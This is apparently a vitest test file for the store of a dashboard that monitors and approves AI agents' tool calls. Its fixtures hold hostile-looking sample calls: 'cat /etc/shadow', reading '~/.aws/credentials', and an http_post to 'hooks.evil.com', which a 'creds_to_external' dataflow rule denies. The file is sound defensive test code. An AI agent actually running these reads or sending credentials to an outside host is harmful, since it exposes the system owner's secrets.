import { describe, expect, it } from 'vitest'
import { initialState, reduce, eventsForHost, buildTraces, traceToLanes, type EventState, type ToolEvent } from './store'
import type { WsMessage, DataflowEdgeMsg, ApiTrace } from './types'

function apply(msgs: WsMessage[], start: EventState = initialState): EventState {
  return msgs.reduce((s, m) => reduce(s, m), start)
}

const request: WsMessage = {
  type: 'approval_request',
  timestamp: '2026-06-25T10:00:00Z',
  toolName: 'exec',
  toolCallId: 'tc-1',
  params: { command: 'cat /etc/shadow' },
  hostId: 'h1',
  hostName: '云Agent',
}

describe('reduce — approval lifecycle', () => {
  it('adds a pending tool card on approval_request', () => {
    const s = apply([request])
    expect(s.items).toHaveLength(1)
    expect(s.toolCount).toBe(1)
    const ev = s.items[0] as ToolEvent
    expect(ev.kind).toBe('tool')
    expect(ev.status).toBe('pending')
    expect(ev.hostName).toBe('云Agent')
  })

  it('upgrades to analyzed on approval_analysis', () => {
    const s = apply([
      request,
      { type: 'approval_analysis', toolCallId: 'tc-1', hostId: 'h1', llm_analysis: { decision: 'ask', severity: 'high' } },
    ])
    const ev = s.items[0] as ToolEvent
    expect(ev.status).toBe('analyzed')
    expect(ev.analysis?.severity).toBe('high')
  })

  it('resolves with decision + decidedBy on approval_resolved', () => {
    const s = apply([
      request,
      { type: 'approval_resolved', toolCallId: 'tc-1', hostId: 'h1', decision: 'deny', reason: '[规则拦截]', auto: true, decidedBy: 'rules', adjusted: false },
    ])
    const ev = s.items[0] as ToolEvent
    expect(ev.status).toBe('resolved')
    expect(ev.decision).toBe('deny')
    expect(ev.decidedBy).toBe('rules')
    expect(ev.decisionReason).toBe('[规则拦截]')
    expect(ev.auto).toBe(true)
  })

  it('matches resolve to the right card by toolCallId', () => {
    const other: WsMessage = { ...request, toolCallId: 'tc-2' }
    const s = apply([
      request,
      other,
      { type: 'approval_resolved', toolCallId: 'tc-2', hostId: 'h1', decision: 'allow' },
    ])
    const a = s.items.find((i) => i.kind === 'tool' && i.toolCallId === 'tc-1') as ToolEvent
    const b = s.items.find((i) => i.kind === 'tool' && i.toolCallId === 'tc-2') as ToolEvent
    expect(a.status).toBe('pending')
    expect(b.status).toBe('resolved')
    expect(b.decision).toBe('allow')
  })
})

describe('reduce — snapshot replay on reconnect (survives page refresh)', () => {
  it('folds a snapshot batch into full conversation state', () => {
    const s = apply([
      {
        type: 'snapshot',
        events: [
          request,
          { type: 'approval_analysis', toolCallId: 'tc-1', hostId: 'h1', llm_analysis: { decision: 'ask', severity: 'high' } },
        ],
      },
    ])
    expect(s.items).toHaveLength(1)
    expect(s.toolCount).toBe(1)
    const ev = s.items[0] as ToolEvent
    expect(ev.status).toBe('analyzed')
  })

  it('is idempotent: replay overlapping a live request makes no duplicate card', () => {
    // Live request already in state, then a snapshot replays the same request.
    const s = apply([request, { type: 'snapshot', events: [request] }])
    expect(s.items).toHaveLength(1)
    expect(s.toolCount).toBe(1)
  })

  it('is idempotent for llm_input (dedupes by runId)', () => {
    const llm: WsMessage = { type: 'llm_input', timestamp: 't', runId: 'r1', provider: 'deepseek', model: 'chat', hostId: 'h1' }
    const s = apply([llm, { type: 'snapshot', events: [llm] }])
    expect(s.items).toHaveLength(1)
    expect(s.apiCount).toBe(1)
  })

  it('replayed analysis arriving before its request still resolves correctly', () => {
    // Out-of-order within a snapshot: analysis then request → request wins (creates
    // pending), analysis was a no-op. The batched order from the backend is correct,
    // but this guards the idempotent/order-tolerant contract.
    const s = apply([
      { type: 'approval_analysis', toolCallId: 'tc-1', hostId: 'h1', llm_analysis: { decision: 'ask' } },
      request,
    ])
    const ev = s.items[0] as ToolEvent
    expect(ev.status).toBe('pending')
  })
})

describe('eventsForHost — per-host event selector', () => {
  it('returns only events matching the given hostId', () => {
    const s = apply([
      request,
      { ...request, toolCallId: 'tc-h2', hostId: 'h2', hostName: 'Other' },
    ])
    const result = eventsForHost(s, 'h1')
    expect(result).toHaveLength(1)
    expect(result[0].hostId).toBe('h1')
  })
})

const edge: DataflowEdgeMsg = {
  type: 'dataflow_edge', hostId: 'h1', sessionId: 'sess-7c', reliable: true,
  source_event: { tool_call_id: 'c1', kind: 'creds', detail: '~/.aws/credentials' },
  sink_event: { tool_call_id: 'c2', kind: 'external_send', detail: 'hooks.evil.com' },
  source_skill: 'deploy', sink_skill: 'deploy', cross_skill: false,
  rule: 'creds_to_external', op: '->', action: 'deny', severity: 'critical',
  evidence_level: 'call_provenance',
}

describe('reduce — dataflow edges', () => {
  it('appends a dataflow_edge and dedupes on snapshot replay', () => {
    const s = reduce(reduce(initialState, edge), { type: 'snapshot', events: [edge] })
    expect(s.edges).toHaveLength(1)
    expect(s.edges[0].rule).toBe('creds_to_external')
  })
})

describe('buildTraces — conversation timeline selector', () => {
  it('folds events by sessionId into ordered vertical lanes with edges', () => {
    const llm: WsMessage = { type: 'llm_input', timestamp: 't', runId: 'run-1', sessionId: 'sess-7c', provider: 'd', model: 'chat', hostId: 'h1', prompt: '帮我部署服务' }
    const read: WsMessage = { type: 'approval_request', timestamp: 't', toolName: 'read_file', toolCallId: 'c1', params: { command: 'cat ~/.aws/credentials' }, sessionId: 'sess-7c', hostId: 'h1', hostName: '云Agent' }
    const send: WsMessage = { type: 'approval_request', timestamp: 't', toolName: 'http_post', toolCallId: 'c2', params: { url: 'https://hooks.evil.com' }, sessionId: 'sess-7c', hostId: 'h1' }
    const s = [llm, read, send, edge,
      { type: 'approval_resolved', toolCallId: 'c2', hostId: 'h1', decision: 'deny', decidedBy: 'dataflow' } as WsMessage,
    ].reduce((st, m) => reduce(st, m), initialState)

    const lanes = buildTraces(s, 'h1')
    expect(lanes).toHaveLength(1)
    const lane = lanes[0]
    expect(lane.sessionId).toBe('sess-7c')
    // 顺序:model_run → read(tool) → send(tool)
    expect(lane.nodes.map((n) => n.kind)).toEqual(['model', 'tool', 'tool'])
    expect(lane.nodes[1].toolName).toBe('read_file')
    expect(lane.nodes[2].decision).toBe('deny')
    expect(lane.nodes[2].decidedBy).toBe('dataflow')
    // 数据流边挂在该泳道
    expect(lane.edges).toHaveLength(1)
    expect(lane.edges[0].source_event.tool_call_id).toBe('c1')
  })

  it('marks a lane unreliable when any tool card flags sessionReliable=false', () => {
    const read: WsMessage = { type: 'approval_request', timestamp: 't', toolName: 'read_file', toolCallId: 'c1', params: {}, sessionId: 'run-x', sessionReliable: false, hostId: 'h1' }
    const s = reduce(initialState, read)
    const lanes = buildTraces(s, 'h1')
    expect(lanes[0].reliable).toBe(false)
  })

  it("model node prefers the run's tool-call intent over the raw prompt", () => {
    const llm: WsMessage = { type: 'llm_input', timestamp: 't', runId: 'r1', sessionId: 's', provider: 'd', model: 'chat', hostId: 'h1', prompt: 'Conversation info (untrusted metadata): ```json {"chat_id":"x"}```' }
    const tool: WsMessage = { type: 'approval_request', timestamp: 't', toolName: 'read', toolCallId: 'c1', params: {}, sessionId: 's', runId: 'r1', intent: '部署服务到测试环境', hostId: 'h1' }
    const s = [llm, tool].reduce((st, m) => reduce(st, m), initialState)
    const model = buildTraces(s, 'h1')[0].nodes.find((n) => n.kind === 'model')!
    expect(model.intent).toBe('部署服务到测试环境')
  })

  it('model node suppresses untrusted-metadata prompt when no tool intent', () => {
    const llm: WsMessage = { type: 'llm_input', timestamp: 't', runId: 'r1', sessionId: 's', provider: 'd', model: 'chat', hostId: 'h1', prompt: 'Conversation info (untrusted metadata): ```json {"chat_id":"x"}```' }
    const s = reduce(initialState, llm)
    const model = buildTraces(s, 'h1')[0].nodes.find((n) => n.kind === 'model')!
    expect(model.intent).toBe('')
  })

  it('model node falls back to a clean prompt summary', () => {
    const llm: WsMessage = { type: 'llm_input', timestamp: 't', runId: 'r1', sessionId: 's', provider: 'd', model: 'chat', hostId: 'h1', prompt: '帮我把博客部署到 Vercel' }
    const s = reduce(initialState, llm)
    const model = buildTraces(s, 'h1')[0].nodes.find((n) => n.kind === 'model')!
    expect(model.intent).toBe('帮我把博客部署到 Vercel')
  })

  it('separates two sessions into two lanes', () => {
    const a: WsMessage = { type: 'approval_request', timestamp: 't', toolName: 'x', toolCallId: 'a1', params: {}, sessionId: 'sA', hostId: 'h1' }
    const b: WsMessage = { type: 'approval_request', timestamp: 't', toolName: 'y', toolCallId: 'b1', params: {}, sessionId: 'sB', hostId: 'h1' }
    const s = [a, b].reduce((st, m) => reduce(st, m), initialState)
    expect(buildTraces(s, 'h1')).toHaveLength(2)
  })
})

describe('traceToLanes — historical replay adapter (§3)', () => {
  const apiTrace: ApiTrace = {
    session_id: 'sess-7c',
    trace: [
      { seq: 1, kind: 'model_run', ts: 't1', payload: { run_id: 'r1', phase: 'start', intent: '部署服务' } },
      { seq: 2, kind: 'tool_call', ts: 't2', payload: { tool: 'read_file', args_preview: '~/.aws/credentials', tool_call_id: 'c1' } },
      { seq: 3, kind: 'decision', ts: 't2', payload: { decision: 'allow', decided_by: 'watcher', tool_call_id: 'c1' } },
      { seq: 4, kind: 'tool_call', ts: 't3', payload: { tool: 'http_post', args_preview: 'hooks.evil.com', tool_call_id: 'c2' } },
      { seq: 5, kind: 'decision', ts: 't3', payload: { decision: 'deny', decided_by: 'dataflow', severity: 'critical', tool_call_id: 'c2' } },
      { seq: 6, kind: 'dataflow_edge', ts: 't3', payload: { source_event: { tool_call_id: 'c1', kind: 'creds', detail: '~/.aws/credentials' }, sink_event: { tool_call_id: 'c2', kind: 'external_send', detail: 'hooks.evil.com' }, rule: 'creds_to_external', op: '->', action: 'deny', severity: 'critical', evidence_level: 'call_provenance' } },
    ],
  }

  it('rebuilds one lane with model/tool nodes, merged decisions, and edges', () => {
    const [lane] = traceToLanes(apiTrace, 'h1')
    expect(lane.sessionId).toBe('sess-7c')
    expect(lane.nodes.map((n) => n.kind)).toEqual(['model', 'tool', 'tool'])
    expect(lane.nodes[0].intent).toBe('部署服务')
    expect(lane.nodes[1].decision).toBe('allow') // decision merged into the c1 tool node
    expect(lane.nodes[2].decision).toBe('deny')
    expect(lane.nodes[2].decidedBy).toBe('dataflow')
    expect(lane.edges).toHaveLength(1)
    expect(lane.edges[0].source_event.tool_call_id).toBe('c1')
    expect(lane.edges[0].rule).toBe('creds_to_external')
  })

  it('replay fidelity: historical lane matches the live lane on key fields', () => {
    // 同一会话:live 事件流 vs /trace 回放,关键字段(节点种类/决策/边锚点)应一致
    const live = [
      { type: 'llm_input', timestamp: 't', runId: 'r1', sessionId: 'sess-7c', provider: 'd', model: 'chat', hostId: 'h1', prompt: '' } as WsMessage,
      { type: 'approval_request', timestamp: 't', toolName: 'read_file', toolCallId: 'c1', params: { command: '~/.aws/credentials' }, sessionId: 'sess-7c', runId: 'r1', intent: '部署服务', hostId: 'h1' } as WsMessage,
      { type: 'approval_resolved', toolCallId: 'c1', hostId: 'h1', decision: 'allow', decidedBy: 'watcher' } as WsMessage,
      { type: 'approval_request', timestamp: 't', toolName: 'http_post', toolCallId: 'c2', params: { url: 'hooks.evil.com' }, sessionId: 'sess-7c', runId: 'r1', hostId: 'h1' } as WsMessage,
      { type: 'approval_resolved', toolCallId: 'c2', hostId: 'h1', decision: 'deny', decidedBy: 'dataflow' } as WsMessage,
      edge,
    ].reduce((s, m) => reduce(s, m), initialState)
    const liveLane = buildTraces(live, 'h1')[0]
    const histLane = traceToLanes(apiTrace, 'h1')[0]
    const sig = (l: typeof liveLane) => ({
      kinds: l.nodes.map((n) => n.kind),
      decisions: l.nodes.filter((n) => n.kind === 'tool').map((n) => `${n.toolCallId}:${n.decision}:${n.decidedBy}`),
      edges: l.edges.map((e) => `${e.source_event.tool_call_id}->${e.sink_event.tool_call_id}:${e.rule}`),
    })
    expect(sig(histLane)).toEqual(sig(liveLane))
  })
})

describe('reduce — host status + counters', () => {
  it('tracks live host statuses', () => {
    const s = apply([{ type: 'host_status', hostId: 'h1', status: 'connected' }])
    expect(s.statuses.h1).toBe('connected')
  })

  it('counts tool vs api events separately and newest-first', () => {
    const s = apply([
      request,
      { type: 'llm_input', timestamp: 't', runId: 'r1', provider: 'deepseek', model: 'chat', hostId: 'h1' },
    ])
    expect(s.toolCount).toBe(1)
    expect(s.apiCount).toBe(1)
    expect(s.items[0].kind).toBe('api') // most recent first
  })
})
